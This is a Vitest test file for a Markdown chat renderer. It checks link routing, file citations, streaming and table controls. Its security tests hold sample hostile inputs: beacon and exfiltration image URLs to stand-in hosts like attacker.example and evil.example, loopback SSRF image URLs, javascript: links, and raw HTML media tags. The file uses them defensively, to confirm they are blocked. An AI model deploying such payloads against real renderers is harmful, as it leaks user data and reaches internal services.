// @vitest-environment jsdom
import { cleanup, fireEvent, render as baseRender, screen, waitFor } from "@testing-library/react";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { revealInFileManager } from "@/lib/platform";
import { fs, type LocalPathInfo } from "@/lib/api";
import { openBrowserPage, openBrowserTab } from "@/lib/browser";
import { openPanelFile } from "@/lib/editors";
import { openUrl, revealItemInDir } from "@tauri-apps/plugin-opener";
import * as codexCitations from "@/lib/codexCitations";
import * as textLinksMod from "@terminalx/portable/textLinks";
import { codePlugin, Markdown } from "./Markdown";
import { setPrefs } from "@/lib/prefs";
import { TooltipProvider } from "@/components/ui/tooltip";

const render = (ui: Parameters<typeof baseRender>[0], options?: Parameters<typeof baseRender>[1]) => baseRender(ui, { wrapper: TooltipProvider, ...options });

vi.mock("@/lib/theme", () => ({ useTheme: () => ({ resolvedMode: "light" }) }));
vi.mock("@/lib/api", () => ({ fs: { inspectPath: vi.fn(), openPath: vi.fn() } }));
vi.mock("@/lib/browser", () => ({ openBrowserTab: vi.fn().mockResolvedValue("page"), openBrowserPage: vi.fn().mockResolvedValue("page") }));
vi.mock("@/lib/editors", () => ({ fileKind: () => "text", hasFileTabs: () => false, openFile: vi.fn(), openPanelFile: vi.fn(), openPanelImage: vi.fn() }));
vi.mock("@tauri-apps/plugin-opener", () => ({ openPath: vi.fn(), openUrl: vi.fn(), revealItemInDir: vi.fn() }));

const context = { sessionId: "render-origin", cwd: "/workspace" };
const textFile = (path: string, rel: string): LocalPathInfo => ({ path, root: path.slice(0, -rel.length - 1), rel, kind: "file", text: true });

beforeEach(() => {
  if (!Element.prototype.scrollTo) Element.prototype.scrollTo = () => {};
  vi.clearAllMocks();
  setPrefs({ linkBrowser: "system" });
  vi.mocked(fs.inspectPath).mockImplementation(async (_base, path) => path.startsWith("/")
    ? textFile(path, path.split("/").pop()!)
    : ({ path: `/workspace/${path}`, root: "/workspace", rel: path, kind: "file", text: true }));
});
afterEach(cleanup);

describe("untrusted PR markdown", () => {
  it("blocks remote images and local/application destinations, including code and citations", async () => {
    const prose = '[website](https://example.test/review) [local](/Applications/Terminal.app) [file](file:///Applications/Terminal.app) [email](mailto:person@example.test) [relative](README.md) [routed](streamdown:terminalx/%2FApplications%2FTerminal.app)\n\n![tracking pixel](https://untrusted.example/pixel.png)\n\n`file:///Applications/Terminal.app`\n\n```text\nfile:///Applications/Terminal.app\n```\n\n:codex-file-citation{path="/Applications/Terminal.app" purpose="output"}';
    const { container } = render(<Markdown text={prose} remoteImages={false} webLinksOnly linkContext={context} />);
    const website = await screen.findByRole("link", { name: "website" });
    expect(screen.getAllByRole("link")).toEqual([website]);
    expect(container.querySelector("img")).toBeNull();
    expect(screen.getByText("tracking pixel (image blocked)")).toBeTruthy();
    for (const label of ["local", "file", "email", "relative", "routed"]) {
      fireEvent.click(screen.getByText(label));
      fireEvent.contextMenu(screen.getByText(label));
    }
    expect(fs.inspectPath).not.toHaveBeenCalled();
    expect(fs.openPath).not.toHaveBeenCalled();
    expect(openPanelFile).not.toHaveBeenCalled();
    expect(openUrl).not.toHaveBeenCalled();
    expect(screen.queryByRole("menu")).toBeNull();
    fireEvent.click(website);
    expect(openUrl).toHaveBeenCalledExactlyOnceWith("https://example.test/review");
  });

  it("keeps the restriction for settled chunks while streaming", async () => {
    const settled = '[local](/Applications/Terminal.app)\n\n' + 'a'.repeat(3100) + '\n\n';
    const { rerender } = render(<Markdown text={`${settled}![pixel](https://untrusted.example/pixel.png)`} streaming remoteImages={false} webLinksOnly />);
    expect(screen.queryByRole("link")).toBeNull();
    expect(document.querySelector("img")).toBeNull();
    rerender(<Markdown text={`${settled}done`} streaming remoteImages={false} webLinksOnly />);
    expect(screen.queryByRole("link")).toBeNull();
    expect(fs.inspectPath).not.toHaveBeenCalled();
  });
});

describe("rendered chat links", () => {
  it("activates URLs inside inline code and fenced code, and copies the destination", async () => {
    const copy = vi.fn().mockResolvedValue(undefined);
    Object.defineProperty(navigator, "clipboard", { value: { writeText: copy }, configurable: true });
    render(<Markdown text={'`https://example.test/inline`\n\n```js\nconst url = "https://example.test/code?q=1#part";\n```'} linkContext={context} />);
    const code = await screen.findByRole("link", { name: "https://example.test/code?q=1#part" });
    fireEvent.click(code);
    expect(openUrl).toHaveBeenCalledWith("https://example.test/code?q=1#part");
    expect(screen.getByRole("link", { name: "https://example.test/inline" })).toBeDefined();
    fireEvent.contextMenu(code);
    fireEvent.click(await screen.findByRole("menuitem", { name: "Copy link" }));
    await waitFor(() => expect(copy).toHaveBeenCalledWith("https://example.test/code?q=1#part"));
    expect(document.querySelector("pre code")?.textContent).toBe('const url = "https://example.test/code?q=1#part";');
  });

  it("leaves file names in inline and fenced code as text, not web links", async () => {
    render(<Markdown text={"Edit `mcp.rs` and `AGENTS.md`.\n\n```\nsupervision.rs  92 KB\n```"} linkContext={context} />);
    expect(await screen.findByText("mcp.rs")).toBeDefined();
    expect(screen.getByText("AGENTS.md")).toBeDefined();
    expect(screen.queryAllByRole("link")).toEqual([]);
  });

  it("opens and copies links on cloud transcripts that have no local workspace", async () => {
    setPrefs({ linkBrowser: "terminalx" });
    render(<Markdown text="[Docs](https://example.test/cloud)" />);
    fireEvent.click(screen.getByRole("link", { name: "Docs" }));
    expect(openUrl).toHaveBeenCalledWith("https://example.test/cloud");
    expect(openBrowserTab).not.toHaveBeenCalled();
  });
  it("offers the chooser for Markdown links and autolinks in ask mode", async () => {
    setPrefs({ linkBrowser: "ask" });
    render(<Markdown text={'[site](https://example.test)\n\n<https://example.test/auto>'} linkContext={context} />);
    for (const name of ["site", "https://example.test/auto"]) {
      fireEvent.click(await screen.findByRole("link", { name }));
      const chooser = await screen.findByRole("dialog", { name: "Open website link" });
      expect(openBrowserTab).not.toHaveBeenCalled();
      fireEvent.keyDown(chooser, { key: "Escape" });
      await waitFor(() => expect(screen.queryByRole("dialog")).toBeNull());
    }
  });

  it("routes Markdown links and rendered autolinks through the same captured context", async () => {
    render(<Markdown text={'[source](src/index.ts:12:3)\n\n<http://localhost:4173/path?q=1#result>'} linkContext={context} />);
    fireEvent.click(await screen.findByRole("link", { name: "source" }));
    await waitFor(() => expect(openPanelFile).toHaveBeenCalledWith("render-origin", "/workspace", "src/index.ts", { line: 12, col: 3 }, "/workspace"));

    fireEvent.click(screen.getByRole("link", { name: "http://localhost:4173/path?q=1#result" }));
    await waitFor(() => expect(openUrl).toHaveBeenCalledExactlyOnceWith("http://localhost:4173/path?q=1#result"));
    expect(openBrowserTab).not.toHaveBeenCalled();
  });

  it("preserves file URL line fragments and encoded literal delimiters through Streamdown", async () => {
    render(<Markdown text={'[jump](file:///tmp/note.md#L12C3) [literal](file:///tmp/report%23L12)'} linkContext={context} />);
    fireEvent.click(await screen.findByRole("link", { name: "jump" }));
    await waitFor(() => expect(fs.inspectPath).toHaveBeenCalledWith("/workspace", "/tmp/note.md"));
    expect(openPanelFile).toHaveBeenCalledWith("render-origin", "/tmp", "note.md", { line: 12, col: 3 }, "/workspace");

    fireEvent.click(screen.getByRole("link", { name: "literal" }));
    await waitFor(() => expect(fs.inspectPath).toHaveBeenCalledWith("/workspace", "/tmp/report#L12"));
    expect(openPanelFile).toHaveBeenLastCalledWith("render-origin", "/tmp", "report#L12", undefined, "/workspace");
  });

  it("routes reference-style file URLs and relative line targets without changing image definitions", async () => {
    render(<Markdown text={'[note][note-ref] [source][source-ref]\n\n![pixel][pixel-ref]\n\n[note-ref]: file:///tmp/note.md#L12\n[source-ref]: src/index.ts:7:2\n[pixel-ref]: data:image/gif;base64,R0lGODlhAQABAAAAACw='} linkContext={context} />);
    fireEvent.click(await screen.findByRole("link", { name: "note" }));
    await waitFor(() => expect(openPanelFile).toHaveBeenCalledWith("render-origin", "/tmp", "note.md", { line: 12, col: undefined }, "/workspace"));
    fireEvent.click(screen.getByRole("link", { name: "source" }));
    await waitFor(() => expect(openPanelFile).toHaveBeenCalledWith("render-origin", "/workspace", "src/index.ts", { line: 7, col: 2 }, "/workspace"));
    // The definition was not converted into a routed link; Streamdown retains
    // ownership of image safety and may block this deliberately tiny payload.
    expect(document.body.textContent).toContain("[Image blocked: pixel]");
  });

  it("routes top-level file line references and honors the first CommonMark definition", async () => {
    render(<Markdown text={'[readme](README.md:12) [main](main.rs:12:3) [first][same]\n\n[same]: first.md:4\n[same]: second.md:9'} linkContext={context} />);
    fireEvent.click(await screen.findByRole("link", { name: "readme" }));
    fireEvent.click(screen.getByRole("link", { name: "main" }));
    fireEvent.click(screen.getByRole("link", { name: "first" }));
    await waitFor(() => expect(openPanelFile).toHaveBeenCalledTimes(3));
    expect(openPanelFile).toHaveBeenNthCalledWith(1, "render-origin", "/workspace", "README.md", { line: 12, col: undefined }, "/workspace");
    expect(openPanelFile).toHaveBeenNthCalledWith(2, "render-origin", "/workspace", "main.rs", { line: 12, col: 3 }, "/workspace");
    expect(openPanelFile).toHaveBeenNthCalledWith(3, "render-origin", "/workspace", "first.md", { line: 4, col: undefined }, "/workspace");
  });

  it("keeps the chat workspace when following a web link from an outside Markdown preview", async () => {
    const { rerender } = render(<Markdown text="[outside](/tmp/Outside.md)" linkContext={context} />);
    fireEvent.click(await screen.findByRole("link", { name: "outside" }));
    await waitFor(() => expect(openPanelFile).toHaveBeenCalledWith("render-origin", "/tmp", "Outside.md", undefined, "/workspace"));

    const previewContext = { ...context, basePath: "/tmp" };
    rerender(<Markdown text="[web](https://example.test/from-preview) [nested](nested/Next.md)" linkContext={previewContext} />);
    fireEvent.click(await screen.findByRole("link", { name: "web" }), { shiftKey: true, metaKey: true, ctrlKey: true });
    await waitFor(() => expect(openBrowserPage).toHaveBeenCalledWith("/workspace", "https://example.test/from-preview", { showInPanel: true }));
    fireEvent.click(screen.getByRole("link", { name: "nested" }));
    await waitFor(() => expect(fs.inspectPath).toHaveBeenLastCalledWith("/tmp", "nested/Next.md"));
  });

  it("keeps the routed link across streaming-to-static rendering and opens once per activation", async () => {
    const { rerender } = render(<Markdown text="Visit [docs](README.md)" streaming linkContext={context} />);
    expect(await screen.findByRole("link", { name: "docs" })).toBeTruthy();
    rerender(<Markdown text="Visit [docs](README.md)" linkContext={context} />);
    fireEvent.click(await screen.findByRole("link", { name: "docs" }));
    await waitFor(() => expect(fs.inspectPath).toHaveBeenCalledTimes(1));
    expect(openPanelFile).toHaveBeenCalledTimes(1);
  });

  it("keeps a settled anchor, its focus, and its open context menu mounted while the stream tail changes", async () => {
    let resolve!: (value: LocalPathInfo) => void;
    vi.mocked(fs.inspectPath).mockReturnValue(new Promise((done) => { resolve = done; }));
    const settled = "[settled](README.md)\n\n" + "a".repeat(3100) + "\n\n";
    const { container, rerender } = render(<Markdown text={`${settled}first tail`} streaming linkContext={context} />);
    const before = await screen.findByRole("link", { name: "settled" });
    before.focus();
    rerender(<Markdown text={`${settled}second tail`} streaming linkContext={context} />);
    const focused = container.querySelector<HTMLAnchorElement>("a")!;
    expect(focused).toBe(before);
    expect(document.activeElement).toBe(before);

    fireEvent.contextMenu(before);
    expect(await screen.findByRole("menuitem", { name: "Checking destination…" })).toBeTruthy();

    rerender(<Markdown text={`${settled}changed tail`} streaming linkContext={context} />);
    const after = container.querySelector<HTMLAnchorElement>("a")!;
    expect(after).toBe(before);
    expect(screen.getByRole("menuitem", { name: "Checking destination…" })).toBeTruthy();
    resolve({ path: "/workspace/README.md", root: "/workspace", rel: "README.md", kind: "file", text: true });
    expect(await screen.findByRole("menuitem", { name: "Open in right panel" })).toBeTruthy();
  });

  it("routes keyboard-generated and middle-click activations exactly once each", async () => {
    render(<Markdown text="[site](https://example.test/path)" linkContext={context} />);
    const link = await screen.findByRole("link", { name: "site" });
    link.focus();
    link.click(); // Native click with detail=0 is the activation browsers emit for Enter on an anchor.
    await waitFor(() => expect(openUrl).toHaveBeenCalledExactlyOnceWith("https://example.test/path"));
    const middle = new MouseEvent("auxclick", { bubbles: true, cancelable: true, button: 1 });
    link.dispatchEvent(middle);
    expect(middle.defaultPrevented).toBe(true);
    await waitFor(() => expect(openUrl).toHaveBeenCalledTimes(2));
    expect(openBrowserTab).not.toHaveBeenCalled();
  });

  it("blocks script links and displays a useful error instead of navigating", async () => {
    render(<Markdown text="[unsafe](javascript:alert(1))" linkContext={context} />);
    fireEvent.click(await screen.findByRole("link", { name: "unsafe" }));
    expect((await screen.findByRole("alert")).textContent).toContain("javascript: are not allowed");
    expect(openBrowserTab).not.toHaveBeenCalled();
    expect(fs.inspectPath).not.toHaveBeenCalled();
  });

  it("leaves raw HTML links under Streamdown's sanitizer instead of routing them", async () => {
    render(<Markdown text={'<a href="javascript:alert(1)">raw unsafe</a>'} linkContext={context} />);
    expect(screen.queryByRole("link", { name: "raw unsafe" })).toBeNull();
    expect(document.body.textContent).toContain("raw unsafe");
    expect(openBrowserTab).not.toHaveBeenCalled();
  });
});

describe("Codex file citations (#776)", () => {
  const output = ':codex-file-citation{path="/abs/path/report.xlsx" artifact_kind="workbook" purpose="output"}';
  const workbook: LocalPathInfo = { path: "/abs/path/report.xlsx", root: "/abs/path", rel: "report.xlsx", kind: "file", text: false };

  it("renders an output citation on its own line as one file chip that opens and reveals the file", async () => {
    vi.mocked(fs.inspectPath).mockResolvedValue(workbook);
    const { container } = render(<Markdown text={`Here is the summary workbook.\n\n${output}`} linkContext={context} />);
    const link = await screen.findByRole("link", { name: "report.xlsx" });
    expect(screen.getAllByRole("link")).toHaveLength(1);
    expect(link.dataset.fileChip).toBe("true");
    expect(link.getAttribute("title")).toBe("/abs/path/report.xlsx");
    expect(link.closest("p")?.textContent).toBe("report.xlsx");
    expect(container.textContent?.replace(/\s+/g, " ")).toBe("Here is the summary workbook. report.xlsx");
    expect(container.textContent).not.toContain("codex-file-citation");

    fireEvent.click(link);
    const confirmDialog = await screen.findByRole("dialog", { name: "Confirm external open" });
    expect(confirmDialog.textContent).toContain("/abs/path/report.xlsx");
    expect(fs.openPath).not.toHaveBeenCalled();
    fireEvent.click(screen.getByRole("button", { name: "Open" }));
    await waitFor(() => expect(fs.openPath).toHaveBeenCalledWith("/abs/path/report.xlsx"));
    expect(fs.inspectPath).toHaveBeenCalledWith("/workspace", "/abs/path/report.xlsx");
    expect(openPanelFile).not.toHaveBeenCalled();

    fireEvent.contextMenu(link);
    expect(await screen.findByRole("menuitem", { name: "Open with default application" })).toBeTruthy();
    fireEvent.click(screen.getByRole("menuitem", { name: revealInFileManager }));
    await waitFor(() => expect(revealItemInDir).toHaveBeenCalledWith("/abs/path/report.xlsx"));
  });

  it("renders a source citation inside its sentence with its locator, leaving the prose around it alone", async () => {
    render(<Markdown text={'The review of :codex-file-citation{path="/abs/report.xlsx" sheet="Revenue Model" range="C27" purpose="source"} is due *Friday*; see also :codex-file-citation{path="/abs/review.pdf" page_number="3" purpose="source"}.'} linkContext={context} />);
    const cell = await screen.findByRole("link", { name: "report.xlsx · Revenue Model!C27" });
    expect(cell.dataset.fileChip).toBeUndefined();
    expect(screen.getByRole("link", { name: "review.pdf · p. 3" })).toBeTruthy();
    expect(cell.closest("p")?.textContent).toBe("The review of report.xlsx · Revenue Model!C27 is due Friday; see also review.pdf · p. 3.");
    expect(cell.closest("p")?.querySelector("em")?.textContent).toBe("Friday");
  });

  it("renders a Google Drive citation as one web link with a short label, not an autolink of its URL", async () => {
    const url = "https://docs.google.com/spreadsheets/d/1AbC_d-Ef/edit#gid=0";
    render(<Markdown text={`:codex-file-citation{path="${url}" purpose="output"}`} linkContext={context} />);
    const link = await screen.findByRole("link", { name: "Google Sheets file" });
    expect(screen.getAllByRole("link")).toHaveLength(1);
    expect(link.getAttribute("title")?.split("\n")[0]).toBe(url);
    fireEvent.click(link);
    expect(openUrl).toHaveBeenCalledExactlyOnceWith(url);
  });

  it("gives a path with spaces, _, *, # or non-ASCII characters the destination of the same Markdown link", async () => {
    const path = "/abs/my *draft* _final_ #2 Отчёт.xlsx";
    render(<Markdown text={`:codex-file-citation{path="${path}" purpose="source"} or [same](<${path}>)`} linkContext={context} />);
    fireEvent.click(await screen.findByRole("link", { name: "my *draft* _final_ #2 Отчёт.xlsx" }));
    fireEvent.click(screen.getByRole("link", { name: "same" }));
    await waitFor(() => expect(fs.inspectPath).toHaveBeenCalledTimes(2));
    expect(vi.mocked(fs.inspectPath).mock.calls).toEqual([["/workspace", path], ["/workspace", path]]);
  });

  it("links a citation on a transcript without a workspace", async () => {
    render(<Markdown text={output} />);
    expect((await screen.findByRole("link", { name: "report.xlsx" })).getAttribute("title")).toBe("/abs/path/report.xlsx");
  });

  it("keeps the marker literal in code, in a link's text, and when it is malformed", async () => {
    const text = [
      "`" + output + "`",
      "```\n" + output + "\n```",
      ':codex-file-citation{purpose="output"} and :codex-file-citation{path="/abs/a.xlsx" and \\:codex-file-citation{path="/abs/b.xlsx"}',
      `[see ${output}](README.md)`,
    ].join("\n\n");
    const { container } = render(<Markdown text={text} linkContext={context} />);
    expect(container.querySelector("p code")?.textContent).toBe(output);
    expect(container.querySelector("pre code")?.textContent).toBe(output);
    expect(container.textContent).toContain(':codex-file-citation{purpose="output"} and :codex-file-citation{path="/abs/a.xlsx" and :codex-file-citation{path="/abs/b.xlsx"}');
    expect(screen.getAllByRole("link").map((link) => link.textContent)).toEqual([`see ${output}`]);
  });

  it("still completes unfinished Markdown while streaming without reading into a citation's path", async () => {
    const cited = ':codex-file-citation{path="/abs/*draft_ [v2] `final`.xlsx" purpose="source"}';
    const { container, rerender } = render(<Markdown text={`See ${cited} and **bold`} streaming linkContext={context} />);
    expect(screen.getByRole("link", { name: "*draft_ [v2] `final`.xlsx" })).toBeTruthy();
    expect(container.querySelector('[data-streamdown="strong"]')?.textContent).toBe("bold");
    expect(container.textContent).toBe("See *draft_ [v2] `final`.xlsx and bold");
    // remend returns early once it closes an unfinished link; the citation still comes back whole.
    rerender(<Markdown text={`See ${cited} and [docs](README`} streaming linkContext={context} />);
    expect(screen.getAllByRole("link").map((link) => link.textContent)).toEqual(["*draft_ [v2] `final`.xlsx", "docs"]);
    expect(container.textContent).toBe("See *draft_ [v2] `final`.xlsx and docs");
  });

  it("holds back a citation while it streams, then shows it whole", async () => {
    const { container, rerender } = render(<Markdown text={'Here it is.\n\n:codex-file-citation{path="https://docs.google.com/spreadsheets/d/1Ab'} streaming linkContext={context} />);
    expect(container.textContent).toBe("Here it is.");
    expect(screen.queryByRole("link")).toBeNull();
    rerender(<Markdown text={'Here it is.\n\n:codex-file-ci'} streaming linkContext={context} />);
    expect(container.textContent).toBe("Here it is.");
    rerender(<Markdown text={`Here it is.\n\n${output}`} streaming linkContext={context} />);
    expect((await screen.findByRole("link", { name: "report.xlsx" })).dataset.fileChip).toBe("true");
    rerender(<Markdown text={`Here it is.\n\n${output}`} linkContext={context} />);
    expect(screen.getAllByRole("link")).toHaveLength(1);
  });
});


it("blocks remote image loads in untrusted PR prose while preserving the image description", () => {
  const { container } = render(<Markdown text="![build screenshot](https://untrusted.example/track.png)" remoteImages={false} />);
  expect(container.querySelector("img")).toBeNull();
  expect(screen.getByText("build screenshot (image blocked)")).toBeTruthy();
});

describe("S-22: Markdown privacy & raw HTML media stripping", () => {
  it("defaults remoteImages to false and blocks both remote and loopback images", () => {
    const { container } = render(
      <Markdown text={"![beacon](https://attacker.example/leak?t=1)\n\n![ssrf](http://127.0.0.1:8080/admin)"} />,
    );
    expect(container.querySelector("img")).toBeNull();
    expect(screen.getByText("beacon (image blocked)")).toBeTruthy();
    expect(screen.getByText("ssrf (image blocked)")).toBeTruthy();
  });

  it("blocks loopback SSRF images even when remoteImages is explicitly true", () => {
    const { container } = render(
      <Markdown text={"![ssrf1](http://127.0.0.1:9999/secret)\n\n![ssrf2](http://localhost:3000/api)\n\n![ssrf3](http://[::1]:8000/x)"} remoteImages />,
    );
    expect(container.querySelector("img")).toBeNull();
    expect(screen.getByText("ssrf1 (image blocked)")).toBeTruthy();
    expect(screen.getByText("ssrf2 (image blocked)")).toBeTruthy();
    expect(screen.getByText(/ssrf3/i).textContent).toMatch(/blocked/i);
  });

  it("strips raw HTML <picture>, <source srcset>, <video>, <audio>, and <iframe> tags", () => {
    const rawHtml = [
      '<picture><source srcset="https://evil.example/leak?secret=1" media="(min-width: 1px)"><img src="https://evil.example/fallback.png" alt="fallback"></picture>',
      '<video src="https://evil.example/v.mp4" poster="https://evil.example/p.png"></video>',
      '<audio src="https://evil.example/a.mp3"></audio>',
      '<iframe src="https://evil.example/frame"></iframe>',
      '<img src="https://evil.example/plain.png" srcset="https://evil.example/2x.png 2x" alt="plain">',
    ].join("\n\n");
    const { container } = render(<Markdown text={rawHtml} remoteImages={false} webLinksOnly />);
    expect(container.querySelector("picture")).toBeNull();
    expect(container.querySelector("source")).toBeNull();
    expect(container.querySelector("video")).toBeNull();
    expect(container.querySelector("audio")).toBeNull();
    expect(container.querySelector("iframe")).toBeNull();
    expect(container.querySelector("img")).toBeNull();
    expect(container.innerHTML).not.toContain("srcset");
    expect(container.innerHTML).not.toContain("evil.example/leak");
  });
});

describe("MarkdownTable floating controls", () => {
  it("floats compact table actions on hover/focus without adding an empty top header bar", () => {
    const md = "| Name | Status |\n| --- | --- |\n| Alpha | Ready |";
    const { container } = render(<Markdown text={md} />);
    const wrapper = container.querySelector<HTMLElement>('[data-streamdown="table-wrapper"]');
    const toolbar = container.querySelector<HTMLElement>("[data-chat-table-toolbar]");
    const table = container.querySelector<HTMLElement>('table[data-streamdown="table"]');

    expect(wrapper).toBeTruthy();
    expect(wrapper?.className).toContain("group/table");
    expect(wrapper?.className).toContain("relative");
    expect(toolbar).toBeTruthy();
    expect(toolbar?.dataset.floating).toBe("true");
    expect(toolbar?.className).toContain("absolute");
    expect(toolbar?.className).toContain("opacity-0");
    expect(toolbar?.className).toContain("group-hover/table:opacity-100");
    expect(toolbar?.className).toContain("group-focus-within/table:opacity-100");
    expect(table?.className).toContain("my-0!");

    expect(screen.getByRole("button", { name: "Copy table" })).toBeTruthy();
    expect(screen.getByRole("button", { name: "Download table" })).toBeTruthy();
    expect(screen.getByRole("button", { name: "View fullscreen" })).toBeTruthy();
  });
});

describe("step results in assistant text", () => {
  const step = JSON.stringify({ ok: false, action: "navigate", intent: "Open the docs", error: "page.goto: net::ERR_NAME_NOT_RESOLVED at https://docs.example.test/guide", saved_to: "/Users/someone/.cache/steps/out.json" });

  it("renders a recognised step fence as a step row, with its raw output redacted", async () => {
    const { container } = render(<Markdown text={"Tried it:\n\n```json\n" + step + "\n```"} linkContext={context} />);
    const row = await screen.findByTestId("step-result");
    expect(row.getAttribute("data-ok")).toBe("false");
    expect(container.querySelector("pre")).toBeNull();
    fireEvent.click(screen.getByRole("button", { expanded: false }));
    expect(screen.getByTestId("step-result-raw").textContent).toContain("Show raw output");
    expect(container.textContent).not.toContain("/Users/someone");
  });

  it("renders an untyped step fence as a step row too", async () => {
    render(<Markdown text={"```\n" + step + "\n```"} linkContext={context} />);
    expect(await screen.findByTestId("step-result")).toBeTruthy();
  });

  it("leaves an ordinary json fence as a code block", async () => {
    const { container } = render(<Markdown text={'```json\n{"name": "terminalx", "ok": true}\n```'} linkContext={context} />);
    await waitFor(() => expect(container.querySelector("pre")).not.toBeNull());
    expect(screen.queryByTestId("step-result")).toBeNull();
    expect(container.querySelector("pre code")?.textContent).toContain('"name": "terminalx"');
  });

  it("keeps untrusted text's step fence literal", async () => {
    const { container } = render(<Markdown text={"```json\n" + step + "\n```"} webLinksOnly linkContext={context} />);
    await waitFor(() => expect(container.querySelector("pre")).not.toBeNull());
    expect(screen.queryByTestId("step-result")).toBeNull();
  });
});

it("stops colouring a long block of code when it leaves the screen, and finishes one that stays", async () => {
  const code = (name: string) => Array.from({ length: 1_500 }, (_, i) => `const ${name}${i} = ${i};`).join("\n");
  const draw = (name: string) => render(<Markdown text={`\`\`\`ts\n${code(name)}\n\`\`\``} />);
  // Its last line as the store has it, asked for as the chat asks.
  const end = (name: string) => codePlugin.highlight({ code: code(name), language: "typescript", themes: codePlugin.getThemes() })?.tokens.at(-1);
  draw("stays");
  const leaving = draw("leaves");
  // Its first colours are drawn, the rest is on its way.
  await waitFor(() => expect(leaving.container.querySelector('pre code span[style*="color"]')).not.toBeNull(), { timeout: 8_000 });
  leaving.unmount();
  await waitFor(() => expect(end("stays")?.length).toBeGreaterThan(1), { timeout: 8_000 });
  await new Promise((done) => setTimeout(done, 1_000));
  expect(end("leaves")).toHaveLength(1);
}, 12_000);

describe("streaming open code fence fast path", () => {
  it("renders a streaming open code fence directly without re-running completeStreamingMarkdown on appends and transitions cleanly on close", async () => {
    const completeSpy = vi.spyOn(codexCitations, "completeStreamingMarkdown");
    const intro = "Here is the implementation:\n\n";
    const { container, rerender } = render(
      <Markdown text={`${intro}\`\`\`typescript\nconst line0 = 0;\n`} streaming linkContext={context} />,
    );
    expect(container.querySelector('[data-streamdown="code-block-header"]')?.textContent).toContain("typescript");
    expect(container.querySelector("pre code")?.textContent).toBe("const line0 = 0;");
    expect(screen.getByText("Here is the implementation:")).toBeTruthy();

    // Settled prose above the open fence is rendered statically once; appending code lines
    // must NOT invoke completeStreamingMarkdown (remend) or re-mount the prose paragraph.
    const proseEl = screen.getByText("Here is the implementation:");
    completeSpy.mockClear();
    let acc = `${intro}\`\`\`typescript\nconst line0 = 0;\n`;
    for (let i = 1; i <= 10; i++) {
      acc += `const line${i} = ${i};\n`;
      rerender(<Markdown text={acc} streaming linkContext={context} />);
    }
    expect(completeSpy).not.toHaveBeenCalled();
    expect(screen.getByText("Here is the implementation:")).toBe(proseEl);
    expect(container.querySelector("pre code")?.textContent).toContain("const line10 = 10;");

    // Once the closing fence arrives, it hands back cleanly to full Streamdown rendering.
    const closed = `${acc}\`\`\`\n`;
    rerender(<Markdown text={closed} streaming linkContext={context} />);
    expect(completeSpy).toHaveBeenCalled();
    expect(container.querySelector("pre code")?.textContent).toContain("const line10 = 10;");

    // Flipping streaming -> false produces the identical settled code block.
    rerender(<Markdown text={closed} streaming={false} linkContext={context} />);
    expect(container.querySelector('[data-streamdown="code-block-header"]')?.textContent).toContain("typescript");
    expect(container.querySelector("pre code")?.textContent).toContain("const line10 = 10;");
    completeSpy.mockRestore();
  });

  it("detects URLs incrementally while a streaming open code fence grows and skips textLinks when absent", async () => {
    const textLinksSpy = vi.spyOn(textLinksMod, "textLinks");
    const hasLinkSpy = vi.spyOn(textLinksMod, "hasTextLink");

    const prefix = "```ts\nconst a = 1;\n";
    const { rerender } = render(<Markdown text={prefix} streaming linkContext={context} />);
    expect(screen.queryByRole("link")).toBeNull();
    // No URLs in code: LinkedCode Part skips textLinks completely.
    expect(textLinksSpy).not.toHaveBeenCalled();

    // Appending a URL split across two frames is still detected and rendered as a clickable link.
    rerender(<Markdown text={`${prefix}const docs = "htt`} streaming linkContext={context} />);
    expect(screen.queryByRole("link")).toBeNull();

    rerender(<Markdown text={`${prefix}const docs = "https://example.test/docs";\n`} streaming linkContext={context} />);
    const link = await screen.findByRole("link", { name: "https://example.test/docs" });
    fireEvent.click(link);
    expect(openUrl).toHaveBeenCalledWith("https://example.test/docs");

    // Once a URL is confirmed on a completed line, further appended lines skip hasTextLink re-scans.
    hasLinkSpy.mockClear();
    rerender(<Markdown text={`${prefix}const docs = "https://example.test/docs";\nconst b = 2;\n`} streaming linkContext={context} />);
    expect(hasLinkSpy).not.toHaveBeenCalled();
    expect(screen.getByRole("link", { name: "https://example.test/docs" })).toBeTruthy();

    textLinksSpy.mockRestore();
    hasLinkSpy.mockRestore();
  });

  it("respects webLinksOnly inside a streaming open code fence", () => {
    render(
      <Markdown
        text={"```text\nfile:///Applications/Terminal.app\nhttps://example.test/docs\n"}
        streaming
        webLinksOnly
        linkContext={context}
      />,
    );
    expect(screen.queryByRole("link")).toBeNull();
  });

  it("renders streaming diff and mermaid open fences cleanly as code and keeps list/blockquote fences in Streamdown", () => {
    const { container, rerender } = render(
      <Markdown text={"```diff\n-const oldVal = 1;\n+const newVal = 2;\n"} streaming linkContext={context} />,
    );
    expect(container.querySelector('[data-streamdown="code-block-header"]')?.textContent).toContain("diff");
    expect(container.querySelector("pre code")?.textContent).toContain("+const newVal = 2;");

    rerender(<Markdown text={"```mermaid\ngraph TD\n  A --> B\n"} streaming linkContext={context} />);
    expect(container.querySelector('[data-streamdown="code-block-header"]')?.textContent).toContain("mermaid");
    expect(container.querySelector("pre code")?.textContent).toContain("A --> B");

    // Fences inside lists and blockquotes stay in Streamdown so their container markup renders intact.
    rerender(<Markdown text={"- item\n  ```ts\n  const x = 1;\n"} streaming linkContext={context} />);
    expect(container.querySelector("ul li pre code")?.textContent).toContain("const x = 1;");

    rerender(<Markdown text={"> ```ts\n> const y = 2;\n"} streaming linkContext={context} />);
    expect(container.querySelector("blockquote pre code")?.textContent).toContain("const y = 2;");
  });
});
